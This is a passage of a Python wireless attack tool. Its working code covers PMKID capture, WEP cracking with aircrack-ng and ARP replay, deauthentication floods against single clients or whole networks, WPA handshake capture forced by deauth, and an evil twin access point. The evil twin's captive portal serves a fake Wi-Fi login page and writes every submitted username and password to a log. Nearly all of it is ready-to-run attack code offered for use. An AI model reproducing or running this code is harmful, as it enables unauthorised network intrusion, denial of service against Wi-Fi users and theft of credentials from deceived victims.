            print(f"  LIVE CLIENT SCANNER  |  {ssid}  ({bssid})  |  CH:{channel}")
            print(f"  Ctrl+C → stop")
            print("=" * 70)
            with client_lock:
                clist = sorted(client_data.items(), key=lambda x: x[1]["pkts"], reverse=True)
            if not clist:
                print("\n  Listening for clients...\n")
            else:
                rows = []
                for mac, d in clist:
                    rows.append([mac, str(d["signal"] or "N/A"), d["type"],
                                 d["pkts"], d["first"], d["last"]])
                hdrs = ["CLIENT MAC", "PWR", "TYPE", "PKTS", "FIRST", "LAST"]
                if HAS_TABULATE:
                    print(tabulate(rows, headers=hdrs, tablefmt="simple"))
                else:
                    fmt = "{:<19} {:>4}  {:<16} {:>6}  {}  {}"
                    print(fmt.format(*hdrs))
                    print("-" * 70)
                    for row in rows:
                        print(fmt.format(*[str(x) for x in row]))
            print(f"\n  Total: {len(clist)}")
            time.sleep(1)

    print(f"\n  [*] Locking to channel {channel}...")
    set_channel(iface, channel)
    time.sleep(0.3)

    threading.Thread(target=display_clients, daemon=True).start()

    def _sniff():
        try:
            sniff(iface=iface, prn=on_pkt, store=False,
                  stop_filter=lambda _: scan_stop.is_set())
        except Exception:
            pass

    threading.Thread(target=_sniff, daemon=True).start()

    try:
        while not scan_stop.is_set():
            time.sleep(0.2)
    except KeyboardInterrupt:
        pass
    finally:
        scan_stop.set()
        time.sleep(0.5)

    with client_lock:
        with lock:
            for mac in client_data:
                clients[bssid].add(mac)
        found = list(client_data.keys())

    clear()
    print(f"\n  [✓] Client scan done. Found {len(found)} client(s).\n")
    for mac in found:
        d = client_data[mac]
        print(f"    {mac}  PWR:{d['signal']}  TYPE:{d['type']}  PKTS:{d['pkts']}")
    print()
    press_enter()

# ══════════════════════════════════════════════════════════════════════════════
#  PMKID ATTACK
# ══════════════════════════════════════════════════════════════════════════════

def pmkid_attack(iface, target):
    bssid   = target["bssid"]
    ssid    = target["ssid"]
    channel = target["channel"]
    enc     = target["enc"]

    clear()
    print(f"\n  ╔══════════════════════════════════════════════╗")
    print(f"  ║           PMKID ATTACK                       ║")
    print(f"  ╚══════════════════════════════════════════════╝\n")
    print(f"  SSID    : {ssid}")
    print(f"  BSSID   : {bssid}")
    print(f"  Channel : {channel}")
    print(f"  Enc     : {enc}\n")

    if "WPA2" not in enc:
        print(f"  [!] PMKID attack only works on WPA2 networks.")
        press_enter()
        return

    ensure_dir(CAPTURE_DIR)
    pmkid_file = pmkid_path(ssid, bssid)
    capfile    = cap_path(ssid, bssid)

    print(f"  [*] Locking to channel {channel}...")
    set_channel(iface, channel)
    time.sleep(0.5)
    print(f"  [*] Sending association request to trigger PMKID response...")
    print(f"  [*] Timeout: 30 seconds  (no client needed)\n")

    pmkid_found = threading.Event()
    all_pkts    = []
    pmkid_value = [None]
    client_mac  = [None]
    pkt_lock    = threading.Lock()
    sniff_stop  = threading.Event()

    def _extract_pmkid(key_data):
        """
        Walk the EAPOL Key Data IEs looking for a PMKID (16 bytes).
        Handles both RSN IE (tag 0x30) and PMKID KDE (OUI 00-0F-AC type 04).
        Returns the PMKID as a hex string or None.
        """
        i = 0
        while i + 2 <= len(key_data):
            tag    = key_data[i]
            ie_len = key_data[i + 1]
            if i + 2 + ie_len > len(key_data):
                break
            ie = key_data[i + 2: i + 2 + ie_len]

            if tag == 0x30 and ie_len >= 20:
                # RSN Information Element — parse field by field
                try:
                    off = 2 + 4  # skip Version(2) + Group Cipher Suite(4)
                    if off + 2 > len(ie): raise StopIteration
                    pw_cnt = int.from_bytes(ie[off:off+2], 'little'); off += 2 + pw_cnt * 4
                    if off + 2 > len(ie): raise StopIteration
                    akm_cnt = int.from_bytes(ie[off:off+2], 'little'); off += 2 + akm_cnt * 4
                    off += 2  # RSN Capabilities
                    if off + 2 > len(ie): raise StopIteration
                    pmkid_cnt = int.from_bytes(ie[off:off+2], 'little'); off += 2
                    if pmkid_cnt >= 1 and off + 16 <= len(ie):
                        return ie[off: off + 16].hex()
                except (StopIteration, IndexError):
                    pass

            elif tag == 0xDD and ie_len >= 20:
                # Vendor-specific KDE: OUI=00-0F-AC, Type=04 → PMKID
                if ie[:3] == b'\x00\x0f\xac' and ie[3:4] == b'\x04' and len(ie) >= 20:
                    return ie[4:20].hex()

            i += 2 + ie_len
        return None

    def on_pkt(pkt):
        if not pkt.haslayer(Dot11):
            return
        a1  = (pkt[Dot11].addr1 or "").lower()
        a2  = (pkt[Dot11].addr2 or "").lower()
        bl  = bssid.lower()
        if bl in (a1, a2):
            with pkt_lock:
                all_pkts.append(pkt)
        if not pkt.haslayer(EAPOL):
            return
        if a2 != bl:
            return
        raw = bytes(pkt[EAPOL])
        try:
            if len(raw) < 99:
                return
            kd_len = int.from_bytes(raw[97:99], 'big')
            if kd_len == 0 or 99 + kd_len > len(raw):
                return
            key_data = raw[99: 99 + kd_len]
            pmkid_hex = _extract_pmkid(key_data)
            if pmkid_hex:
                with pkt_lock:
                    pmkid_value[0] = pmkid_hex
                    client_mac[0]  = a1
                print(f"\r  [★] PMKID: {pmkid_hex}    ")
                pmkid_found.set()
        except Exception:
            pass

    threading.Thread(
        target=lambda: sniff(iface=iface, prn=on_pkt, store=False,
                             stop_filter=lambda _: sniff_stop.is_set()),
        daemon=True
    ).start()
    time.sleep(0.2)

    assoc_stop = threading.Event()

    def send_assoc():
        fake = "02:" + ":".join(f"{random.randint(0,255):02x}" for _ in range(5))
        client_mac[0] = fake
        probe = (RadioTap() /
                 Dot11(type=0, subtype=4, addr1="ff:ff:ff:ff:ff:ff",
                       addr2=fake, addr3=bssid) /
                 Dot11Elt(ID=0, info=ssid.encode()) /
                 Dot11Elt(ID=1, info=b'\x82\x84\x8b\x96\x24\x30\x48\x6c') /
                 Dot11Elt(ID=3, info=bytes([channel])))
        sendp(probe, iface=iface, verbose=False, count=3)
        time.sleep(0.2)
        auth = (RadioTap() /
                Dot11(type=0, subtype=11, addr1=bssid, addr2=fake, addr3=bssid) /
                Dot11Auth(algo=0, seqnum=1, status=0))
        sendp(auth, iface=iface, verbose=False, count=3)
        time.sleep(0.3)
        assoc = (RadioTap() /
                 Dot11(type=0, subtype=0, addr1=bssid, addr2=fake, addr3=bssid) /
                 Dot11AssoReq(cap=0x1104, listen_interval=100) /
                 Dot11Elt(ID=0, info=ssid.encode()) /
                 Dot11Elt(ID=1, info=b'\x82\x84\x8b\x96\x24\x30\x48\x6c') /
                 Dot11Elt(ID=3, info=bytes([channel])) /
                 Dot11Elt(ID=48, info=(b'\x01\x00\x00\x0f\xac\x04\x01\x00'
                                       b'\x00\x0f\xac\x04\x01\x00\x00\x0f\xac\x02'
                                       b'\x00\x00\x01\x00' + bytes(16))))
        sendp(assoc, iface=iface, verbose=False, count=3)

    def assoc_loop():
        burst = 0
        while not assoc_stop.is_set() and not pmkid_found.is_set():
            burst += 1
            send_assoc()
            print(f"\r  [>] Burst #{burst}...          ", end="", flush=True)
            time.sleep(3)

    threading.Thread(target=assoc_loop, daemon=True).start()

    try:
        pmkid_found.wait(timeout=30)
    except KeyboardInterrupt:
        pass

    assoc_stop.set()
    sniff_stop.set()
    time.sleep(0.5)
    print()

    with pkt_lock:
        pmkid_val = pmkid_value[0]
        cl_mac    = client_mac[0]
        pkts_copy = list(all_pkts)

    if pmkid_val:
        print(f"\n  [★] PMKID captured!")
        print(f"  PMKID  : {pmkid_val}")
        bssid_hex = bssid.replace(":", "")
        cl_hex    = (cl_mac or "").replace(":", "")
        ssid_hex  = ssid.encode().hex()
        line      = f"{pmkid_val}*{bssid_hex}*{cl_hex}*{ssid_hex}"
        wrpcap(capfile, pkts_copy)
        with open(pmkid_file, "w") as f:
            f.write(line + "\n")
        print(f"  Cap    : {capfile}")
        print(f"  PMKID  : {pmkid_file}")
        print(f"\n  hashcat -m 22301 {pmkid_file} {DEFAULT_WORDLIST}")
        with lock:
            handshakes.add(bssid)
        if safe_input("\n  Crack with aircrack-ng now? [y/N]: ").strip().lower() == "y":
            crack_handshake(capfile, bssid, ssid, wordlist=DEFAULT_WORDLIST, skip_prompt=True)
        else:
            press_enter()
    else:
        print(f"\n  [✗] PMKID not captured. AP may not support it — try handshake capture.")
        press_enter()

# ══════════════════════════════════════════════════════════════════════════════
#  WEP CRACKING
# ══════════════════════════════════════════════════════════════════════════════

def wep_attack(iface, target):
    bssid   = target["bssid"]
    ssid    = target["ssid"]
    channel = target["channel"]
    enc     = target["enc"]

    clear()
    print(f"\n  ╔══════════════════════════════════════════════╗")
    print(f"  ║           WEP CRACK ATTACK                   ║")
    print(f"  ╚══════════════════════════════════════════════╝\n")
    print(f"  SSID    : {ssid}")
    print(f"  BSSID   : {bssid}")
    print(f"  Channel : {channel}")
    print(f"  Enc     : {enc}\n")

    if "WEP" not in enc:
        print(f"  [!] Not WEP ({enc}). Use handshake capture for WPA/WPA2.")
        press_enter()
        return

    ensure_dir(CAPTURE_DIR)
    safe       = re.sub(r'[^a-zA-Z0-9_-]', '_', ssid)
    cap_prefix = f"{CAPTURE_DIR}/WEP_{safe}_{bssid.replace(':','')}"
    cap_file   = f"{cap_prefix}-01.cap"

    print(f"  [*] Plan: airodump-ng → aireplay-ng ARP replay → aircrack-ng")
    print(f"  [*] Need ~20k–85k IVs (usually < 2 min with injection)\n")

    iv_target = safe_int("  IV target (default 50000): ", default=50000)
    if iv_target < 5000:
        iv_target = 5000

    set_channel(iface, channel)
    time.sleep(0.3)

    airodump_proc = subprocess.Popen(
        f"airodump-ng --bssid {bssid} --channel {channel} "
        f"--write {cap_prefix} --output-format pcap {iface}",
        shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
    )
    time.sleep(2)
    aireplay_proc = subprocess.Popen(
        f"aireplay-ng -3 -b {bssid} {iface}",
        shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
    )

    print(f"  [*] Collecting IVs... target {iv_target:,}  |  Ctrl+C to crack early\n")
    iv_count = 0
    start    = time.time()

    def count_ivs():
        nonlocal iv_count
        if not os.path.exists(cap_file):
            return
        try:
            from scapy.layers.dot11 import Dot11WEP
            pkts     = rdpcap(cap_file)
            iv_count = sum(1 for p in pkts if p.haslayer(Dot11WEP))
        except Exception:
            try:
                iv_count = len(rdpcap(cap_file))
            except Exception:
                pass

    try:
        while True:
            time.sleep(3)
            count_ivs()
            elapsed = int(time.time() - start)
            rate    = iv_count // max(elapsed, 1)
            eta     = (iv_target - iv_count) // max(rate, 1) if rate > 0 else 999
            print(f"\r  IVs: {iv_count:>7,}/{iv_target:,}  Rate:{rate}/s  ETA:{eta}s  "
                  f"Elapsed:{elapsed}s   ", end="", flush=True)
            if iv_count >= iv_target:
                print(f"\n\n  [★] Target reached! Cracking...")
                break
    except KeyboardInterrupt:
        print(f"\n\n  [*] Stopped at {iv_count:,} IVs")

    aireplay_proc.terminate()
    airodump_proc.terminate()
    time.sleep(1)

    candidates = sorted(
        [f for f in os.listdir(CAPTURE_DIR)
         if f.startswith(f"WEP_{safe}") and f.endswith(".cap")],
        key=lambda f: os.path.getmtime(f"{CAPTURE_DIR}/{f}"),
        reverse=True   # newest first
    )
    # Also accept the exact name airodump writes
    for suffix in ["-01.cap", "-02.cap", "-03.cap"]:
        exact = f"{cap_prefix}{suffix}"
        if os.path.exists(exact) and exact not in [f"{CAPTURE_DIR}/{c}" for c in candidates]:
            candidates.insert(0, os.path.basename(exact))

    cap_use = (f"{CAPTURE_DIR}/{candidates[0]}" if candidates
               else cap_file if os.path.exists(cap_file) else None)

    if not cap_use:
        print(f"  [!] Capture file not found.")
        press_enter()
        return

    print(f"\n  [*] Cracking {cap_use}...\n")
    print("  " + "─" * 60)
    wep_key = None
    try:
        proc = subprocess.Popen(
            f'aircrack-ng -b "{bssid}" "{cap_use}"',
            shell=True, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
            text=True, bufsize=1
        )
        for line in proc.stdout:
            print(f"  {line}", end="", flush=True)
            if "KEY FOUND" in line:
                m = re.search(r'\[\s*(.+?)\s*\]', line)
                if m:
                    wep_key = m.group(1)
        proc.wait()
    except KeyboardInterrupt:
        print("\n  [!] Interrupted.")

    print("\n  " + "─" * 60)
    if wep_key:
        print(f"\n  ╔══════════════════════════════════════════════╗")
        print(f"  ║  ★ WEP KEY CRACKED!                          ║")
        print(f"  ║  Network : {ssid:<35}║")
        print(f"  ║  WEP Key : {wep_key:<35}║")
        print(f"  ╚══════════════════════════════════════════════╝\n")
    else:
        print(f"\n  [✗] Not cracked. Try higher IV target (100k+).")
    press_enter()

# ══════════════════════════════════════════════════════════════════════════════
#  DEAUTH
# ══════════════════════════════════════════════════════════════════════════════

def build_deauth_pkts(bssid, victim, reason=7):
    p1 = RadioTap() / Dot11(addr1=victim, addr2=bssid,  addr3=bssid) / Dot11Deauth(reason=reason)
    p2 = RadioTap() / Dot11(addr1=bssid,  addr2=victim, addr3=bssid) / Dot11Deauth(reason=reason)
    return p1, p2

def send_deauth_burst(iface, bssid, victim, count=1):
    sent = 0
    for _ in range(count):
        p1, p2 = build_deauth_pkts(bssid, victim)
        sendp(p1, iface=iface, verbose=False)
        sendp(p2, iface=iface, verbose=False)
        sent += 2
    return sent

def deauth_menu(iface, target):
    clear()
    bssid = target["bssid"]
    print(f"\n  ╔══════════════════════════════════════╗")
    print(f"  ║         DEAUTH ATTACK SETUP          ║")
    print(f"  ╚══════════════════════════════════════╝\n")
    print(f"  SSID    : {target['ssid']}")
    print(f"  BSSID   : {bssid}")
    print(f"  Channel : {target['channel']}\n")

    known = list(clients.get(bssid, []))
    print(f"  Known clients ({len(known)}):")
    for i, c in enumerate(known):
        print(f"    [{i}] {c}")
    if not known:
        print(f"    (none — broadcast will still work)")

    print(f"\n  [1] Broadcast — kick ALL")
    if known:
        print(f"  [2] Target specific client")
    print(f"  [0] Cancel\n")

    mode = safe_input("  Mode: ").strip()
    if mode == "0" or not mode:
        return

    client_mac = None
    if mode == "2" and known:
        idx = safe_int(f"  Client index: ", default=0)
        if 0 <= idx < len(known):
            client_mac = known[idx]

    count = safe_int("  Bursts? (0=infinite, default 100): ", default=100)
    if count == 0:
        count = 999_999_999

    victim = client_mac or "ff:ff:ff:ff:ff:ff"
    set_channel(iface, target["channel"])
    time.sleep(0.3)
    print(f"\n  [*] Deauthing {victim}  |  Ctrl+C to stop\n")
    sent = 0
    try:
        for i in range(count):
            sent += send_deauth_burst(iface, bssid, victim)
            print(f"\r  Sent: {sent} pkts  burst {i+1}", end="", flush=True)
            time.sleep(0.1)
    except KeyboardInterrupt:
        pass
    print(f"\n\n  [✓] Done. Total: {sent} pkts")
    press_enter()

# ══════════════════════════════════════════════════════════════════════════════
#  EVIL TWIN AP  +  CAPTIVE PORTAL
#  Clone the target SSID. Run hostapd + dnsmasq. Continuously deauth real AP.
#  Optional captive portal: HTTP server on port 80 that serves a fake login
#  page and logs every credential submitted.
# ══════════════════════════════════════════════════════════════════════════════

EVIL_TWIN_DIR = "/tmp/evil_twin"

def evil_twin_check_deps():
    return [d for d in ["hostapd", "dnsmasq"] if not check_dep_optional(d)]

def evil_twin_attack(iface_mon, target):
    bssid   = target["bssid"]
    ssid    = target["ssid"]
    channel = target["channel"]

    clear()
    print(f"\n  ╔══════════════════════════════════════════════╗")
    print(f"  ║           EVIL TWIN AP                       ║")
    print(f"  ╚══════════════════════════════════════════════╝\n")
    print(f"  Cloning  : {ssid}")
    print(f"  BSSID    : {bssid}")
    print(f"  Channel  : {channel}\n")

    missing = evil_twin_check_deps()
    if missing:
        print(f"  [!] Missing: {', '.join(missing)}")
        print(f"  [!] sudo pacman -S {' '.join(missing)}")
        press_enter()
        return

    # Find managed interface for hosting AP — check BEFORE doing anything else
    all_ifaces = [i.strip() for i in
                  run("iw dev | awk '/Interface/{print $2}'").stdout.splitlines()
                  if i.strip()]
    ap_iface = next((i for i in all_ifaces if "mon" not in i), None)
    if not ap_iface:
        print(f"  ╔══════════════════════════════════════════════╗")
        print(f"  ║  [!] SINGLE ADAPTER — CANNOT RUN EVIL TWIN  ║")
        print(f"  ╚══════════════════════════════════════════════╝\n")
        print(f"  Evil Twin requires TWO wireless adapters:")
        print(f"    • Adapter 1 ({iface_mon}) — monitor mode (deauth real AP)")
        print(f"    • Adapter 2 — managed mode  (host the fake AP)\n")
        print(f"  Your system only has one wireless interface.")
        print(f"  Plug in a USB WiFi adapter and try again.\n")
        press_enter()
        return

    ap_ip      = "192.168.99.1"
    dhcp_start = "192.168.99.10"
    dhcp_end   = "192.168.99.50"

    print(f"  [*] AP interface  : {ap_iface}")
    print(f"  [*] Monitor iface : {iface_mon}")
    print(f"  [*] AP IP         : {ap_ip}\n")

    # Ask captive portal option
    print(f"  [1] Evil Twin only   (clients get internet via NAT)")
    print(f"  [2] Evil Twin + Captive Portal  (fake login page, credential harvest)\n")
    mode = safe_input("  Mode [1/2]: ").strip()
    use_portal = (mode == "2")

    if safe_input("\n  Launch? [y/N]: ").strip().lower() != "y":
        return

    ensure_dir(EVIL_TWIN_DIR)
    cred_log  = f"{EVIL_TWIN_DIR}/credentials.log"
    dhcp_log  = f"{EVIL_TWIN_DIR}/clients.log"
    stop_et   = threading.Event()
    procs     = []

    # ── Write configs ─────────────────────────────────────────────────────────
    with open(f"{EVIL_TWIN_DIR}/hostapd.conf", "w") as f:
        f.write(f"interface={ap_iface}\ndriver=nl80211\nssid={ssid}\n"
                f"hw_mode=g\nchannel={channel}\nmacaddr_acl=0\n"
                f"ignore_broadcast_ssid=0\nauth_algs=1\nwpa=0\n")

    with open(f"{EVIL_TWIN_DIR}/dnsmasq.conf", "w") as f:
        f.write(f"interface={ap_iface}\n"
                f"dhcp-range={dhcp_start},{dhcp_end},255.255.255.0,12h\n"
                f"dhcp-option=3,{ap_ip}\ndhcp-option=6,{ap_ip}\n"
                f"server=8.8.8.8\nlog-queries\nlog-dhcp\n"
                f"listen-address={ap_ip}\nbind-interfaces\n")
        if use_portal:
            # Redirect all DNS to our portal
            f.write(f"address=/#/{ap_ip}\n")

    try:
        # ── Interface setup ───────────────────────────────────────────────────
        run(f"ip link set {ap_iface} up")
        run(f"ip addr flush dev {ap_iface}")
        run(f"ip addr add {ap_ip}/24 dev {ap_iface}")
        time.sleep(0.5)

        run("echo 1 > /proc/sys/net/ipv4/ip_forward")
        gw = run("ip route | grep default | awk '{print $5}' | head -1").stdout.strip()
        if gw and gw != ap_iface:
            run(f"iptables -t nat -A POSTROUTING -o {gw} -j MASQUERADE")
            run(f"iptables -A FORWARD -i {ap_iface} -o {gw} -j ACCEPT")
            run(f"iptables -A FORWARD -i {gw} -o {ap_iface} -m state --state RELATED,ESTABLISHED -j ACCEPT")
            print(f"  [*] NAT via {gw} — clients get internet")
        if use_portal:
            # Redirect all port 80 to our portal
            run(f"iptables -t nat -A PREROUTING -i {ap_iface} -p tcp --dport 80 -j DNAT --to-destination {ap_ip}:80")

        # ── hostapd ───────────────────────────────────────────────────────────
        hp = subprocess.Popen(f"hostapd {EVIL_TWIN_DIR}/hostapd.conf",
                              shell=True, stdout=subprocess.PIPE,
                              stderr=subprocess.STDOUT, text=True, bufsize=1)
        procs.append(hp)
        time.sleep(2)
        if hp.poll() is not None:
            print(f"  [!] hostapd failed:\n{hp.stdout.read()}")
            press_enter()
            return

        # ── dnsmasq ───────────────────────────────────────────────────────────
        dm = subprocess.Popen(
            f"dnsmasq -C {EVIL_TWIN_DIR}/dnsmasq.conf --no-daemon --log-facility={dhcp_log}",
            shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        procs.append(dm)
        time.sleep(1)
        print(f"  [✓] Evil Twin AP running: {ssid}")

        # ── Captive portal HTTP server ────────────────────────────────────────
        portal_proc = [None]
        creds       = []
        cred_lock   = threading.Lock()

        if use_portal:
            portal_html = f"""<!DOCTYPE html>
<html><head><meta charset="utf-8">
<title>{ssid} — Wi-Fi Login</title>
<style>
  body{{font-family:Arial,sans-serif;background:#f0f4f8;display:flex;
       justify-content:center;align-items:center;height:100vh;margin:0}}
  .box{{background:#fff;padding:36px 40px;border-radius:12px;
        box-shadow:0 4px 24px rgba(0,0,0,0.12);min-width:320px;text-align:center}}
  h2{{margin:0 0 6px;color:#1a1a2e}}
  p{{color:#666;font-size:14px;margin:0 0 24px}}
  input{{width:100%;padding:12px;margin:8px 0;border:1px solid #ddd;
         border-radius:6px;font-size:15px;box-sizing:border-box}}
  button{{width:100%;padding:12px;background:#2563eb;color:#fff;border:none;
          border-radius:6px;font-size:16px;cursor:pointer;margin-top:8px}}
  button:hover{{background:#1d4ed8}}
  .logo{{font-size:32px;margin-bottom:12px}}
</style></head>
<body><div class="box">
  <div class="logo">📶</div>
  <h2>{ssid}</h2>
  <p>Enter your Wi-Fi password to continue</p>
  <form method="POST" action="/login">
    <input type="text"     name="username" placeholder="Username / Email" required>
    <input type="password" name="password" placeholder="Wi-Fi Password"   required>
    <button type="submit">Connect</button>
  </form>
</div></body></html>"""

            success_html = """<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>Connected</title>
<style>body{{font-family:Arial,sans-serif;display:flex;justify-content:center;
align-items:center;height:100vh;background:#f0f4f8}}
.box{{background:#fff;padding:36px;border-radius:12px;text-align:center;
box-shadow:0 4px 24px rgba(0,0,0,0.12)}}
h2{{color:#16a34a}}</style></head>
<body><div class="box"><div style="font-size:48px">✓</div>
<h2>Connected!</h2><p>You are now connected to the internet.</p>
</div></body></html>"""

            with open(f"{EVIL_TWIN_DIR}/portal.html", "w") as pf:
                pf.write(portal_html)

            import http.server, urllib.parse

            class PortalHandler(http.server.BaseHTTPRequestHandler):
                def log_message(self, fmt, *args):
                    pass   # silence default logging

                def do_GET(self):
                    self.send_response(200)
                    self.send_header("Content-Type", "text/html")
                    self.end_headers()
                    self.wfile.write(portal_html.encode())

                def do_POST(self):
                    length = int(self.headers.get("Content-Length", 0))
                    body   = self.rfile.read(length).decode("utf-8", errors="replace")
                    params = urllib.parse.parse_qs(body)
                    user   = params.get("username", [""])[0]
                    pw     = params.get("password",  [""])[0]
                    src_ip = self.client_address[0]
                    ts     = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
                    entry  = {"time": ts, "ip": src_ip, "user": user, "pass": pw}
                    with cred_lock:
                        creds.append(entry)
                    with open(cred_log, "a") as cf:
                        cf.write(json.dumps(entry) + "\n")
                    print(f"\n  [★] CREDENTIAL: {src_ip}  user={user!r}  pass={pw!r}")
                    self.send_response(200)
                    self.send_header("Content-Type", "text/html")
                    self.end_headers()
                    self.wfile.write(success_html.encode())

            def run_portal():
                try:
                    srv = http.server.HTTPServer((ap_ip, 80), PortalHandler)
                    srv.timeout = 1
                    while not stop_et.is_set():
                        srv.handle_request()
                except Exception as e:
                    pass

            portal_thread = threading.Thread(target=run_portal, daemon=True)
            portal_thread.start()
            print(f"  [✓] Captive portal active at http://{ap_ip}")
            print(f"  [*] Credentials saved to: {cred_log}")

        # ── Deauth loop ───────────────────────────────────────────────────────
        known = list(clients.get(bssid, []))
        def deauth_loop():
            while not stop_et.is_set():
                send_deauth_burst(iface_mon, bssid, "ff:ff:ff:ff:ff:ff", count=5)
                for c in known:
                    if stop_et.is_set():
                        break
                    send_deauth_burst(iface_mon, bssid, c, count=3)
                time.sleep(1)

        threading.Thread(target=deauth_loop, daemon=True).start()

        # ── Client monitor ────────────────────────────────────────────────────
        connected = {}
        conn_lock  = threading.Lock()

        def monitor_dhcp():
            while not stop_et.is_set():
                if os.path.exists(dhcp_log):
                    try:
                        with open(dhcp_log) as lf:
                            for line in lf:
                                if "DHCPACK" in line or "DHCPREQUEST" in line:
                                    parts = line.split()
                                    if len(parts) >= 7:
                                        ip  = parts[4]
                                        mac = parts[6]
                                        with conn_lock:
                                            connected[mac] = {
                                                "ip": ip,
                                                "time": datetime.now().strftime("%H:%M:%S")
                                            }
                    except Exception:
                        pass
                time.sleep(2)

        threading.Thread(target=monitor_dhcp, daemon=True).start()

        # ── Live display ──────────────────────────────────────────────────────
        try:
            while not stop_et.is_set():
                clear()
                print(f"\n  ╔══════════════════════════════════════════════════════════╗")
                print(f"  ║  EVIL TWIN RUNNING  |  Ctrl+C to stop                    ║")
                print(f"  ╚══════════════════════════════════════════════════════════╝")
                print(f"  SSID: {ssid}  |  IP: {ap_ip}  |  CH: {channel}")
                if use_portal:
                    print(f"  Captive portal: http://{ap_ip}  |  Creds: {cred_log}")
                print(f"  Time: {datetime.now().strftime('%H:%M:%S')}\n")

                with conn_lock:
                    cl = dict(connected)
                with cred_lock:
                    cr = list(creds)

                print(f"  ── CONNECTED CLIENTS ({len(cl)}) ────────────────────────────────")
                if cl:
                    for mac, info in cl.items():
                        print(f"    ★ {mac}  {info['ip']}  {info['time']}")
                else:
                    print(f"    (none yet — waiting for deauth to push clients over)")

                if use_portal:
                    print(f"\n  ── CAPTURED CREDENTIALS ({len(cr)}) ───────────────────────────")
                    if cr:
                        for e in cr[-10:]:   # show last 10
                            print(f"    [{e['time']}]  {e['ip']}  "
                                  f"user={e['user']!r}  pass={e['pass']!r}")
                    else:
                        print(f"    (none yet)")
                time.sleep(2)
        except KeyboardInterrupt:
            pass

    finally:
        print(f"\n\n  [*] Shutting down...")
        stop_et.set()
        for p in procs:
            try:
                p.terminate(); p.wait(timeout=3)
            except Exception:
                pass
        run("pkill -f hostapd"); run("pkill -f dnsmasq")
        run("iptables -t nat -F"); run("iptables -F FORWARD")
        run("echo 0 > /proc/sys/net/ipv4/ip_forward")
        run(f"ip addr flush dev {ap_iface}")
        run(f"ip link set {ap_iface} down")
        print(f"  [✓] Evil Twin stopped.")

        # Final credential summary
        if use_portal and os.path.exists(cred_log):
            print(f"\n  ── CAPTURED CREDENTIALS ────────────────────────────────")
            with open(cred_log) as cf:
                lines = cf.readlines()
            if lines:
                for line in lines:
                    try:
                        e = json.loads(line)
                        print(f"    [{e['time']}]  {e['ip']}  "
                              f"user={e['user']!r}  pass={e['pass']!r}")
                    except Exception:
                        pass
            else:
                print(f"    (no credentials captured)")
        press_enter()

# ══════════════════════════════════════════════════════════════════════════════
#  HANDSHAKE CAPTURE
# ══════════════════════════════════════════════════════════════════════════════

def capture_handshake(iface, target, auto_crack=False, wordlist=None):
    ensure_dir(CAPTURE_DIR)
    bssid   = target["bssid"]
    ssid    = target["ssid"]
    channel = target["channel"]
    capfile = cap_path(ssid, bssid)

    clear()
    print(f"\n  ╔══════════════════════════════════════════════╗")
    print(f"  ║       WPA HANDSHAKE CAPTURE                  ║")
    print(f"  ╚══════════════════════════════════════════════╝\n")
    print(f"  SSID    : {ssid}")
    print(f"  BSSID   : {bssid}")
    print(f"  Channel : {channel}")
    print(f"  Output  : {capfile}\n")

    set_channel(iface, channel)
    time.sleep(0.5)
    known_clients = list(clients.get(bssid, []))
    print(f"  [*] Known clients: {len(known_clients)}")
    print(f"  [*] Sending deauth every 2s  |  Timeout: 60s\n")

    all_pkts   = []
    eapol_pkts = []
    hs_done    = threading.Event()
    pkt_lock   = threading.Lock()

    def on_pkt(pkt):
        if not pkt.haslayer(Dot11):
            return
        a1 = (pkt[Dot11].addr1 or "").lower()
        a2 = (pkt[Dot11].addr2 or "").lower()
        a3 = (pkt[Dot11].addr3 or "").lower()
        bl = bssid.lower()
        if pkt.haslayer(EAPOL) and bl in (a1, a2):
            with pkt_lock:
                all_pkts.append(pkt)
                if pkt not in eapol_pkts:
                    eapol_pkts.append(pkt)
                count = len(eapol_pkts)
            print(f"\r  [★] EAPOL #{count}/4 captured!          ", end="", flush=True)
            if count >= 4:
                hs_done.set()
            return
        if bl in (a1, a2, a3):
            with pkt_lock:
                all_pkts.append(pkt)

    sniff_stop  = threading.Event()
    deauth_stop = threading.Event()

    def sniff_thread():
        sniff(iface=iface, prn=on_pkt, store=False,
              stop_filter=lambda _: sniff_stop.is_set())

    def deauth_thread():
        burst = 0
        while not deauth_stop.is_set() and not hs_done.is_set():
            burst += 1
            send_deauth_burst(iface, bssid, "ff:ff:ff:ff:ff:ff")
            for c in known_clients:
                if deauth_stop.is_set() or hs_done.is_set():
                    break
                send_deauth_burst(iface, bssid, c)
            print(f"\r  [>] Deauth burst #{burst}...              ", end="", flush=True)
            time.sleep(2)

    threading.Thread(target=sniff_thread,  daemon=True).start()
    threading.Thread(target=deauth_thread, daemon=True).start()

    try:
        hs_done.wait(timeout=60)
    except KeyboardInterrupt:
        pass

    if hs_done.is_set():
        time.sleep(2)

    deauth_stop.set()
    sniff_stop.set()
    time.sleep(0.5)
    print()

    with pkt_lock:
        ep_count  = len(eapol_pkts)
        seen      = set()
        save_pkts = []
        for p in all_pkts:
            if id(p) not in seen:
                seen.add(id(p))
                save_pkts.append(p)

    if ep_count >= 2:
        print(f"\n  [★] Handshake captured! ({ep_count} EAPOL packets)")
        wrpcap(capfile, save_pkts)
        print(f"  [✓] Saved: {capfile}  ({len(save_pkts)} packets)")
        with lock:
            handshakes.add(bssid)
        print(f"\n  [*] Validating...")
        valid, reason = validate_capture(capfile, bssid)
        print(f"  {'[✓]' if valid else '[!]'} {reason}")
        if auto_crack:
            crack_handshake(capfile, bssid, ssid,
                            wordlist or DEFAULT_WORDLIST, skip_prompt=True)
        else:
            press_enter()
    else:
        print(f"\n  [✗] Handshake not captured ({ep_count} EAPOL).")
        print(f"  Make sure a client is connected — run option [1] first.")
        press_enter()

    return ep_count >= 2

# ══════════════════════════════════════════════════════════════════════════════
#  HANDSHAKE VALIDATOR
# ══════════════════════════════════════════════════════════════════════════════

def validate_capture(capfile, bssid):
    if not os.path.exists(capfile):
        return False, "File not found"
    if os.path.getsize(capfile) < 100:
        return False, "File too small"
    try:
        pkts  = rdpcap(capfile)
        bl    = bssid.lower()
        eapol = [p for p in pkts
                 if p.haslayer(Dot11) and p.haslayer(EAPOL)
                 and bl in ((p[Dot11].addr1 or "").lower(),
